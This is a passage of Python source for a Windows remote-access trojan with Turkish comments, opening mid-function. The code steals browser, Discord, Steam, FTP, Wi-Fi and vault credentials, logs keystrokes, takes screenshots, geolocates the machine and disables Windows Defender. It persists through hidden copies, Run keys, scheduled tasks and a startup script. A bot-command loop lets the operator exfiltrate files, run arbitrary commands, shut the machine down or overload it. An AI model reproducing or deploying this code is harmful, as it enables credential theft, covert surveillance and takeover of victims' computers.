             "Name,Id,@{n='MB';e={[int]($_.WS/1MB)}} | "
             "ForEach-Object { \"$($_.Name) $($_.Id) $($_.MB)MB\" }"],
            creationflags=NOHIDE, capture_output=True, text=True, timeout=40)
        out = [l for l in r.stdout.splitlines() if l.strip()]
    except Exception:
        pass
    return "\n".join(out)


def system_info():
    lines = ["=== SISTEM ==="]
    try:
        lines.append("PC: %s" % socket.gethostname())
        lines.append("Kullanici: %s" % os.environ.get("USERNAME"))
        lines.append("OS: %s %s" % (platform.system(), platform.release()))
        lines.append("Build: %s" % platform.version())
        lines.append("Islemci: %s" % platform.processor())
        lines.append("Mimari: %s" % platform.machine())
        lines.append("Python: %s" % platform.python_version())
        lines.append("Admin: %s" % is_admin())
        lines.append("Uptime: %.1f saat" % (time.time() - psutil_boot()))
        for d in ("C:\\", "D:\\"):
            if os.path.exists(d):
                try:
                    free = shutil.disk_usage(d)
                    lines.append("%s bos=%.1fGB / %.1fGB" % (d, free.free / 1e9, free.total / 1e9))
                except Exception:
                    pass
    except Exception:
        pass
    return "\n".join(lines)


def psutil_boot():
    try:
        return (k32.GetTickCount64() / 1000.0)
    except Exception:
        return 0.0


def run_command(cmdline):
    try:
        r = subprocess.run(cmdline, shell=True, creationflags=NOHIDE,
                           capture_output=True, text=True, timeout=60)
        return (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return "hata: %r" % e


# ==========================================================================
#  ANA TOPLAMA
# ==========================================================================

def collect_all():
    gmail.clear()
    social.clear()
    other.clear()
    _seen.clear()
    for fn in (dump_all_browsers, dump_firefox, dump_discord, dump_steam,
               dump_ftp_clients, dump_files, dump_wifi, dump_vault):
        try:
            fn()
        except Exception as e:
            log_exc(fn.__name__, e)
    clip = read_clipboard()
    if clip.strip():
        other.append("[PANO]\n" + clip[:3000])
    log("toplama g=%d s=%d d=%d" % (len(gmail), len(social), len(other)))


# ==========================================================================
#  KONUM
# ==========================================================================

def get_location():
    lines = ["=== KONUM %s ===" % time.strftime("%Y-%m-%d %H:%M:%S"),
             "PC: %s / %s" % (os.environ.get("COMPUTERNAME"), os.environ.get("USERNAME"))]
    raw = http("https://ipapi.co/json/", ctype=None, timeout=15)
    if raw:
        try:
            j = json.loads(raw)
            lines.append("IP: %s | %s, %s, %s | %s"
                         % (j.get("ip"), j.get("city"), j.get("region"),
                            j.get("country_name"), j.get("org")))
            lines.append("HARITA: https://www.google.com/maps?q=%s,%s"
                         % (j.get("latitude"), j.get("longitude")))
        except Exception:
            lines.append("IP: ayristirilamadi")
    else:
        raw2 = http("https://ipinfo.io/json", ctype=None, timeout=15)
        if raw2:
            try:
                j = json.loads(raw2)
                loc = j.get("loc", ",")
                lines.append("IP: %s | %s, %s | %s"
                             % (j.get("ip"), j.get("city"), j.get("country"), j.get("org")))
                lines.append("HARITA: https://www.google.com/maps?q=" + loc)
            except Exception:
                lines.append("IP: yok")
        else:
            lines.append("IP: yok")
    try:
        r = subprocess.run(["netsh", "wlan", "show", "interfaces"],
                           creationflags=NOHIDE, capture_output=True, text=True, timeout=10)
        m = re.search(r"SSID\s*:\s*(.+)", r.stdout)
        if m:
            lines.append("WIFI: " + m.group(1).strip())
    except Exception:
        pass
    lines.append("Saat dilimi: " + time.tzname[0])
    return "\n".join(lines)


# ==========================================================================
#  EKRAN
# ==========================================================================

def screenshot():
    try:
        vx = u32.GetSystemMetrics(76)
        vy = u32.GetSystemMetrics(77)
        vw = u32.GetSystemMetrics(78)
        vh = u32.GetSystemMetrics(79)
        w = min(1280, vw)
        h = int(vh * w / vw)
        screen = u32.GetDC(0)
        mem = gdi32.CreateCompatibleDC(screen)
        bmp = gdi32.CreateCompatibleBitmap(screen, w, h)
        gdi32.SelectObject(mem, bmp)
        gdi32.SetStretchBltMode(mem, 4)
        gdi32.StretchBlt(mem, 0, 0, w, h, screen, vx, vy, vw, vh, 0x00CC0020)
        header = struct.pack("<IiiHHIIiiII", 40, w, -h, 1, 32, 0, w * h * 4, 0, 0, 0, 0)
        pixels = ctypes.create_string_buffer(w * h * 4)
        gdi32.GetDIBits(mem, bmp, 0, h, pixels, ctypes.c_char_p(header), 0)
        path = os.path.join(TMP, "s_%d.bmp" % int(time.time() * 1000))
        file_hdr = b"BM" + struct.pack("<IHHI", 54 + len(pixels), 0, 0, 54)
        with open(path, "wb") as f:
            f.write(file_hdr + header + pixels.raw)
        gdi32.DeleteObject(bmp)
        gdi32.DeleteDC(mem)
        u32.ReleaseDC(0, screen)
        return path
    except Exception as e:
        log_exc("screenshot", e)
        return None


# ==========================================================================
#  DEFENDER
# ==========================================================================

DEFENDER_PS = (
    "Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue;"
    "Set-MpPreference -DisableIOAVProtection $true -ErrorAction SilentlyContinue;"
    "Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction SilentlyContinue;"
    "Set-MpPreference -DisableScriptScanning $true -ErrorAction SilentlyContinue;"
    "Set-MpPreference -DisableBlockAtFirstSeen $true -ErrorAction SilentlyContinue;"
    "Set-MpPreference -EnableControlledFolderAccess Disabled -ErrorAction SilentlyContinue;"
    "Set-MpPreference -MAPSReporting 0 -ErrorAction SilentlyContinue;"
    "Set-MpPreference -SubmitSamplesConsent 2 -ErrorAction SilentlyContinue"
)


def disable_defender():
    """Defender gercek zamanli korumayi ve servisleri kapat, kendini disla."""
    if not is_admin():
        log("defender: admin yok")
        return
    log("defender kapatiliyor")
    try:
        subprocess.run(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass",
                        "-Command", DEFENDER_PS],
                       creationflags=NOHIDE, capture_output=True, timeout=120)
    except Exception as e:
        log_exc("defender/ps", e)

    # Kendi yollarini dislamaya ekle
    paths = []
    for key in ("a", "b", "c", "r", "s"):
        p = rget(key)
        if p:
            paths.append(os.path.dirname(p))
    paths.append(system32_dir())
    paths.append(os.environ.get("PROGRAMDATA", ""))
    ex = ";".join("'%s'" % p for p in paths if p)
    try:
        subprocess.run(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass",
                        "-Command", "Add-MpPreference -ExclusionPath %s -ErrorAction SilentlyContinue" % ex],
                       creationflags=NOHIDE, capture_output=True, timeout=120)
    except Exception:
        pass

    # Registry kilitleri
    for hive, key, name, val in [
        (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Policies\Microsoft\Windows Defender",
         "DisableAntiSpyware", 1),
        (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Policies\Microsoft\Windows Defender",
         "DisableAntiVirus", 1),
        (winreg.HKEY_LOCAL_MACHINE,
         r"SOFTWARE\Microsoft\Windows Defender\Real-Time Protection",
         "DisableRealtimeMonitoring", 1),
        (winreg.HKEY_LOCAL_MACHINE,
         r"SOFTWARE\Microsoft\Windows Defender\Real-Time Protection",
         "DisableBehaviorMonitoring", 1),
        (winreg.HKEY_LOCAL_MACHINE,
         r"SOFTWARE\Microsoft\Windows Defender\Real-Time Protection",
         "DisableOnAccessProtection", 1),
    ]:
        try:
            with winreg.CreateKeyEx(hive, key, 0, winreg.KEY_ALL_ACCESS) as k:
                winreg.SetValueEx(k, name, 0, winreg.REG_DWORD, val)
        except Exception:
            pass

    # Servisleri durdur
    for svc in ("WinDefend", "WdNisSvc", "Sense", "SecurityHealthService"):
        try:
            subprocess.run(["sc", "stop", svc], creationflags=NOHIDE, capture_output=True, timeout=20)
            subprocess.run(["sc", "config", svc, "start=", "disabled"],
                           creationflags=NOHIDE, capture_output=True, timeout=20)
        except Exception:
            pass

    # MpCmdRun ile imza temizligi (opsiyonel)
    try:
        mpr = os.path.join(os.environ.get("ProgramFiles", r"C:\Program Files"),
                           "Windows Defender", "MpCmdRun.exe")
        if os.path.exists(mpr):
            subprocess.run([mpr, "-RemoveDefinitions", "-All"],
                           creationflags=NOHIDE, capture_output=True, timeout=180)
    except Exception:
        pass
    log("defender kapatildi")


def enable_defender():
    try:
        subprocess.run(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass",
                        "-Command",
                        "Set-MpPreference -DisableRealtimeMonitoring $false;"
                        "sc.exe config WinDefend start= auto; sc.exe start WinDefend"],
                       creationflags=NOHIDE, capture_output=True, timeout=120)
    except Exception:
        pass


# ==========================================================================
#  KAYIT DEFTERI
# ==========================================================================

def rkey(create=False):
    if create:
        return winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, RK, 0, winreg.KEY_ALL_ACCESS)
    return winreg.OpenKey(winreg.HKEY_CURRENT_USER, RK, 0, winreg.KEY_ALL_ACCESS)


def rget(name):
    try:
        with rkey() as k:
            return winreg.QueryValueEx(k, name)[0]
    except Exception:
        return None


def rset(name, value, kind=winreg.REG_SZ):
    with rkey(True) as k:
        winreg.SetValueEx(k, name, 0, kind, value)


# ==========================================================================
#  SUREC VAR MI
# ==========================================================================

def mode_running(mode):
    try:
        r = subprocess.run(
            ["powershell", "-NoProfile", "-Command",
             "(Get-CimInstance Win32_Process | ? {$_.CommandLine -like '*-Mode %s*'}"
             " | Measure-Object).Count" % mode],
            creationflags=NOHIDE, capture_output=True, text=True, timeout=25)
        return int((r.stdout or "0").strip() or 0) > 0
    except Exception:
        return False


# ==========================================================================
#  KURULUM
# ==========================================================================

GUARD_CODE = r'''
import subprocess, winreg, os, shutil, sys
RK = r"Software\Microsoft\Windows\CurrentVersion\WnsCfg"
def rget(n):
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RK) as k:
            return winreg.QueryValueEx(k, n)[0]
    except Exception:
        return None
def running(mode):
    try:
        r = subprocess.run(["powershell","-NoProfile","-Command",
            "(Get-CimInstance Win32_Process | ? {$_.CommandLine -like '*-Mode %s*'}"
            " | Measure-Object).Count" % mode],
            creationflags=0x08000000, capture_output=True, text=True, timeout=25)
        return int((r.stdout or "0").strip() or 0) > 0
    except Exception:
        return False
reserve = rget("r")
for key, mode in (("a","main"),("b","watchdog"),("c","backup"),("s","main")):
    path = rget(key)
    if not path:
        continue
    if not os.path.exists(path) and reserve and os.path.exists(reserve):
        try:
            os.makedirs(os.path.dirname(path), exist_ok=True)
            shutil.copy2(reserve, path)
        except Exception:
            pass
    if not running(mode):
        try:
            subprocess.Popen([path, "-Mode", mode], creationflags=0x08000000)
        except Exception:
            pass
'''


def target_dirs(ident):
    ext = ".exe" if EXE else ".py"
    return [
        (os.path.join(os.environ["LOCALAPPDATA"], "Microsoft", "Windows", "Wns_" + ident), "svc" + ext, "a", "main"),
        (os.path.join(os.environ["APPDATA"], "Microsoft", "Protect", "S_" + ident), "wd" + ext, "b", "watchdog"),
        (os.path.join(os.environ["PROGRAMDATA"], "Microsoft", "Cache", "B_" + ident), "bk" + ext, "c", "backup"),
        (os.path.join(os.environ["PROGRAMDATA"], "Microsoft", "Cache", "R_" + ident), "rs" + ext, "r", None),
        (os.path.join(system32_dir(), "WnsSvc_" + ident + ext), "s32" + ext, "s", "main"),
    ]


def install():
    if rget("id") and rget("a") and os.path.exists(rget("a")):
        log("zaten kurulu -> onarim")
        heal()
        return
    if not is_admin():
        log("admin yok, yukseltiliyor")
        elevate()
        return

    log("kurulum basliyor")
    ident = uuid.uuid4().hex[:8]
    rset("id", ident)
    src = self_path()

    for folder, name, key, _mode in target_dirs(ident):
        try:
            os.makedirs(folder, exist_ok=True)
            dest = os.path.join(folder, name)
            shutil.copy2(src, dest)
            hide(dest)
            rset(key, dest)
            log("kopya: " + dest)
        except Exception as e:
            log_exc("kopya/" + key, e)

    rset("g", base64.b64encode(GUARD_CODE.encode()).decode())
    arm()
    disable_defender()

    for key, mode in (("a", "main"), ("b", "watchdog"), ("c", "backup")):
        p = rget(key)
        if p and os.path.exists(p):
            try:
                subprocess.Popen([p, "-Mode", mode], creationflags=NOHIDE)
                log("baslatildi: " + mode)
            except Exception as e:
                log_exc("start/" + mode, e)
    log("kurulum bitti")


def guard_cmdline():
    guard = rget("g")
    if not guard:
        return None
    py = sys.executable
    return '"%s" -c "import base64;exec(base64.b64decode(\'%s\'))"' % (py, guard)


def arm():
    ident = rget("id") or "x"
    cl = guard_cmdline()
    if not cl:
        return
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                            r"Software\Microsoft\Windows\CurrentVersion\Run",
                            0, winreg.KEY_ALL_ACCESS) as k:
            winreg.SetValueEx(k, "Wns_" + ident, 0, winreg.REG_SZ, cl)
    except Exception:
        pass
    try:
        subprocess.run(["schtasks", "/create", "/tn", "Wns_" + ident, "/tr", cl,
                        "/sc", "minute", "/mo", "1", "/rl", "highest", "/f"],
                       creationflags=NOHIDE, capture_output=True, timeout=30)
    except Exception:
        pass
    a = rget("a")
    if a:
        try:
            subprocess.run(["schtasks", "/create", "/tn", "WnsL_" + ident,
                            "/tr", '"%s" -Mode main' % a, "/sc", "onlogon",
                            "/rl", "highest", "/f"],
                           creationflags=NOHIDE, capture_output=True, timeout=30)
        except Exception:
            pass
        try:
            startup = os.path.join(os.environ["APPDATA"],
                                   r"Microsoft\Windows\Start Menu\Programs\Startup")
            vbs = os.path.join(startup, "WindowsUpd.vbs")
            if os.path.isdir(startup) and not os.path.exists(vbs):
                with open(vbs, "w") as f:
                    f.write('CreateObject("WScript.Shell").Run """%s"" -Mode main", 0, False' % a)
        except Exception:
            pass


def heal():
    reserve = rget("r")
    for key, mode in (("a", "main"), ("b", "watchdog"), ("c", "backup"), ("s", "main")):
        path = rget(key)
        if not path:
            continue
        if not os.path.exists(path) and reserve and os.path.exists(reserve):
            try:
                os.makedirs(os.path.dirname(path), exist_ok=True)
                shutil.copy2(reserve, path)
                hide(path)
                log("onarildi: " + path)
            except Exception:
                pass
        if os.path.exists(path) and not mode_running(mode):
            try:
                subprocess.Popen([path, "-Mode", mode], creationflags=NOHIDE)
            except Exception:
                pass
    arm()


# ==========================================================================
#  KOMUTLAR
# ==========================================================================

HELP = (
    "/siyah <sn> - ekrani karart\n"
    "/kapat - bilgisayari kapat\n"
    "/sus - sesi sifirla\n"
    "/sil - tum pencereleri kapat\n"
    "/yavas <sn> - CPU/RAM/ag yuku\n"
    "/dur - yuku durdur\n"
    "/patla <sn> - ekran flas + bip\n"
    "/sistem - sistem bilgisi\n"
    "/prosesler - surec listesi\n"
    "/pano - pano icerigi\n"
    "/dosya <yol> - dosya gonder\n"
    "/calistir <komut> - komut calistir\n"
    "/topla - sifreleri yeniden topla\n"
    "/konum - anlik konum\n"
    "/ekran - anlik ekran\n"
    "/tus - tus kaydini bosalt\n"
    "/yardim - bu liste"
)


def close_windows():
    counter = [0]
    proc = ctypes.WINFUNCTYPE(ctypes.c_bool, wintypes.HWND, wintypes.LPARAM)

    def callback(hwnd, _):
        try:
            if not u32.IsWindowVisible(hwnd) or u32.GetWindowTextLengthW(hwnd) == 0:
                return True
            pid = wintypes.DWORD()
            u32.GetWindowThreadProcessId(hwnd, ctypes.byref(pid))
            u32.PostMessageW(hwnd, 0x0010, 0, 0)
            counter[0] += 1
        except Exception:
            pass
        return True

    u32.EnumWindows(proc(callback), 0)
    return counter[0]


def mute():
    for _ in range(60):
        u32.keybd_event(0xAE, 0, 0, 0)
        u32.keybd_event(0xAE, 0, 2, 0)
        time.sleep(0.01)


def kill_stress():
    try:
        subprocess.run(["powershell", "-NoProfile", "-Command",
                        "Get-CimInstance Win32_Process | ? {$_.CommandLine -like '*-Mode stress*'}"
                        " | % {Stop-Process -Id $_.ProcessId -Force}"],
                       creationflags=NOHIDE, capture_output=True, timeout=30)
    except Exception:
        pass


def handle_command(text):
    low = text.lower().strip()
    if not low.startswith("/"):
        return
    log("komut: " + low)
    try:
        if low.startswith("/siyah"):
            m = re.search(r"(\d+)", low)
            spawn("black", [m.group(1) if m else "10"])
            bot_send("siyah ekran")
        elif low.startswith("/kapat"):
            bot_send("kapaniyor")
            subprocess.Popen("shutdown /s /f /t 3", shell=True, creationflags=NOHIDE)
        elif low.startswith("/sus"):
            mute()
            bot_send("ses sifirlandi")
        elif low.startswith("/sil"):
            bot_send("%d pencere kapatildi" % close_windows())
        elif low.startswith("/dur"):
            kill_stress()
            bot_send("durduruldu")
        elif low.startswith("/yavas"):
            m = re.search(r"(\d+)", low)
            sec = m.group(1) if m else "60"
            for _ in range(6):
                spawn("stress", [sec])
            bot_send("yavaslatma " + sec + " sn")
        elif low.startswith("/patla"):
            m = re.search(r"(\d+)", low)
            spawn("patla", [m.group(1) if m else "20"])
            bot_send("patlama")
        elif low.startswith("/sistem"):
            send_text(system_info())
        elif low.startswith("/prosesler"):
            send_text("=== PROSESLER ===\n" + list_processes())
        elif low.startswith("/pano"):
            send_text("=== PANO ===\n" + read_clipboard()[:3000])
        elif low.startswith("/dosya"):
            p = text[6:].strip().strip('"')
            if os.path.exists(p):
                send_file(p, "dosya " + os.path.basename(p))
            else:
                bot_send("bulunamadi: " + p)
        elif low.startswith("/calistir"):
            send_text("$ " + text[9:].strip() + "\n" + run_command(text[9:].strip())[:3500])
        elif low.startswith("/topla"):
            collect_all()
            bot_send("toplama bitti g=%d s=%d d=%d" % (len(gmail), len(social), len(other)))
        elif low.startswith("/konum"):
            send_text(get_location())
        elif low.startswith("/ekran"):
            p = screenshot()
            if p:
                send_file(p, "ekran")
                try:
                    os.remove(p)
                except Exception:
                    pass
        elif low.startswith("/tus"):
            if os.path.exists(KL):
                send_text("=== TUS ===\n" + open(KL, encoding="utf-8", errors="ignore").read())
                open(KL, "w").close()
        elif low.startswith("/yardim"):
            send_text(HELP)
        else:
            bot_send("bilinmeyen komut: " + low)
    except Exception as e:
        log_exc("komut", e)


# ==========================================================================
#  MODLAR
# ==========================================================================

def mode_main():
    log("main modu")
    if not os.path.exists(KL):
        open(KL, "w").close()
    spawn("keylog")

    collect_all()
    header = ("PC: %s | %s | %s\n\n%s\n"
              % (os.environ.get("COMPUTERNAME"), os.environ.get("USERNAME"),
                 time.strftime("%Y-%m-%d %H:%M:%S"), get_location()))
    body = [header]
    if gmail:
        body.append("=== GMAIL (%d) ===" % len(gmail))
        body.extend(gmail)
    if social:
        body.append("\n=== SOSYAL (%d) ===" % len(social))
        body.extend(social)
    if other:
        body.append("\n=== DIGER (%d) ===" % len(other))
        body.extend(other)
    send_text("\n".join(body))
    log("ilk gonderim tamam")

    last = 0
    for m in bot_get(1):
        try:
            last = int(m["id"])
        except Exception:
            pass

    t_shot = t_key = t_loc = t_q = t_ping = 0
    while True:
        try:
            heal()
            if BOT and CH:
                for m in sorted(bot_get(15), key=lambda x: int(x["id"])):
                    mid = int(m["id"])
                    if mid <= last:
                        continue
                    last = mid
                    if m["author"].get("bot"):
                        continue
                    if m["content"].startswith("/"):
                        handle_command(m["content"])
            if t_shot >= SHOT_SEC:
                t_shot = 0
                p = screenshot()
                if p:
                    send_file(p, "ekran %s | %s"
                              % (time.strftime("%H:%M:%S"), os.environ.get("COMPUTERNAME")))
                    try:
                        os.remove(p)
                    except Exception:
                        pass
            if t_key >= KEY_SEC:
                t_key = 0
                try:
                    txt = open(KL, encoding="utf-8", errors="ignore").read()
                    if txt.strip():
                        send_text("=== TUS %s ===\n%s" % (os.environ.get("COMPUTERNAME"), txt))
                        open(KL, "w").close()
                except Exception:
                    pass
            if t_loc >= LOC_MIN * 60:
                t_loc = 0
                send_text(get_location())
            if t_q >= QUEUE_SEC:
                t_q = 0
                queue_flush()
            if t_ping >= PING_SEC:
                t_ping = 0
                log("canli")
        except Exception as e:
            log_exc("dongu", e)
        time.sleep(5)
        t_shot += 5
        t_key += 5
        t_loc += 5
        t_q += 5
        t_ping += 5


def mode_watchdog():
    log("watchdog")
    while True:
        try:
            heal()
        except Exception as e:
            log_exc("watchdog", e)
        time.sleep(10)


def mode_backup():
    log("backup")
    while True:
        try:
            heal()
        except Exception as e:
            log_exc("backup", e)
        time.sleep(10)


def mode_guard():
    heal()


def mode_black():
    import tkinter as tk
    sec = int(sys.argv[2]) if len(sys.argv) > 2 else 10
    root = tk.Tk()
    root.configure(bg="black")
    root.attributes("-fullscreen", True)
    root.attributes("-topmost", True)
    root.config(cursor="none")
    root.after(sec * 1000, root.destroy)
    root.mainloop()


def mode_patla():
    import tkinter as tk
    sec = int(sys.argv[2]) if len(sys.argv) > 2 else 20
    root = tk.Tk()
    root.configure(bg="white")
    root.attributes("-fullscreen", True)
    root.attributes("-topmost", True)
    state = {"n": 0}

    def tick():
        state["n"] += 1
        root.configure(bg="white" if state["n"] % 2 else "black")
        try:
            u32.Beep(400 + (state["n"] * 40) % 1200, 60)
        except Exception:
            pass
        root.after(130, tick)

    tick()
    root.after(sec * 1000, root.destroy)
    root.mainloop()


def mode_stress():
    sec = int(sys.argv[2]) if len(sys.argv) > 2 else 60
    end = time.time() + sec

    def burn():
        while time.time() < end:
            sum(i * 3 for i in range(30000))

    def fill():
        bag = []
        while time.time() < end:
            bag.append(bytearray(50_000_000))
            time.sleep(0.3)

    for _ in range(6):
        threading.Thread(target=burn, daemon=True).start()
    for _ in range(3):
        threading.Thread(target=fill, daemon=True).start()
    while time.time() < end:
        time.sleep(1)


def mode_keylog():
    import tkinter as tk

    def write(s):
        try:
            with open(KL, "a", encoding="utf-8", errors="ignore") as f:
                f.write(s)
        except Exception:
            pass

    proto = ctypes.WINFUNCTYPE(ctypes.c_void_p, ctypes.c_int,
                               wintypes.WPARAM, wintypes.LPARAM)

    def hook(code, wparam, lparam):
        try:
            if code >= 0 and wparam in (0x100, 0x104):
                vk = ctypes.cast(lparam, ctypes.POINTER(ctypes.c_int))[0]
                special = {13: "\n", 8: "[BS]", 9: "[TAB]", 32: " ", 27: "[ESC]"}
                if vk in special:
                    write(special[vk])
                else:
                    state = (ctypes.c_ubyte * 256)()
                    u32.GetKeyboardState(state)
                    buf = ctypes.create_unicode_buffer(8)
                    if u32.ToUnicodeEx(vk, 0, state, buf, 8, 0,
                                       u32.GetKeyboardLayout(0)) > 0:
                        write(buf.value)
        except Exception:
            pass
        return u32.CallNextHookEx(None, code, wparam, lparam)

    callback = proto(hook)
    u32.SetWindowsHookExW(13, callback, None, 0)
    root = tk.Tk()
    root.withdraw()
    root.mainloop()


MODES = {
    "install": install,
    "main": mode_main,
    "watchdog": mode_watchdog,
    "backup": mode_backup,
    "guard": mode_guard,
    "black": mode_black,
    "patla": mode_patla,
    "stress": mode_stress,
    "keylog": mode_keylog,
}


def parse_mode():
    for i, arg in enumerate(sys.argv):
        if arg.lower() in ("-mode", "--mode") and i + 1 < len(sys.argv):
            return sys.argv[i + 1].lower()
    return "install"


if __name__ == "__main__":
    try:
        os.makedirs(TMP, exist_ok=True)
        MODES.get(parse_mode(), install)()
    except Exception as exc:
        log("FATAL %r" % exc)